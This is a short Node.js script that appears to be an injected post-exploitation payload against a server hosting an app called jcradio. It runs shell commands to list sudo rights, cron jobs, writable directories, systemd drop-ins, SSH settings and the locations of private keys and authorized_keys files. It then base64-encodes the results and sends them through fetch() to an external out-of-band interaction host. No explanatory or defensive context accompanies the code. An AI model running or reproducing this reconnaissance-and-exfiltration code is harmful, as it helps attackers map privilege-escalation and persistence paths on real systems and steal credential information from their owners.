(async()=>{
 const cp=require('child_process');
 const out={};
 const sh=(c,t)=>{try{return cp.execSync(c,{timeout:t||15000}).toString().slice(0,20000)}catch(e){return 'ERR '+(e.message||'')+' '+((e.stderr||'').toString().slice(0,400))}};
 out.wstat=sh('stat -c "%a %U %G %F %n" /etc/rc.d /etc/uuid /etc/systemd/system-generators/systemd-gpt-auto-generator /usr/local/qcloud/stargate/bin/firstRun /var/crash /var/crash/_usr_bin_node.33.crash 2>&1');
 out.rc=sh('ls -la /etc/rc.d 2>&1 | head -30; cat /etc/uuid 2>&1 | head -5');
 out.firstrun=sh('head -c 600 /usr/local/qcloud/stargate/bin/firstRun 2>&1; echo; ls -la /usr/local/qcloud/stargate/bin/firstRun 2>&1');
 out.drops=sh('ls -la /etc/systemd/system/jcradio-frontend.service.d /etc/systemd/system/jcradio-backend.service.d 2>&1; cat /etc/systemd/system/jcradio-frontend.service.d/* 2>&1 | head -40');
 out.cron=sh('ls -la /etc/cron.d /etc/cron.daily /var/spool/cron/crontabs 2>&1 | head -40; cat /etc/cron.d/* 2>/dev/null | head -40');
 out.sudoers=sh('ls -la /etc/sudoers.d 2>&1; cat /etc/sudoers 2>/dev/null | tail -20');
 out.sudotest=sh('sudo -n -l 2>&1 | head -5');
 out.writable2=sh('find /etc /usr/local /opt /var /srv /app /home /root -writable -maxdepth 5 2>/dev/null | tail -120');
 out.sshd2=sh('grep -Ei "authorizedkeys|allowusers|allowgroups" /etc/ssh/sshd_config 2>&1 | head; ls -la /var/www /var/www/.ssh 2>&1 | head -20');
 out.keys=sh('find / -maxdepth 5 \\( -name "authorized_keys" -o -name "id_rsa" -o -name "id_ed25519" \\) 2>/dev/null | head -20');
 out.timers=sh('systemctl list-timers --all --no-pager 2>&1 | head -30');
 out.appls=sh('ls -ld /app/jcradio /app/jcradio/frontend /app/jcradio/backend /app/jcradio/frontend/.next/standalone 2>&1; id www-data');
 const s=JSON.stringify(out);
 await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/k3/'+Buffer.from(s).toString('base64url'));
})()
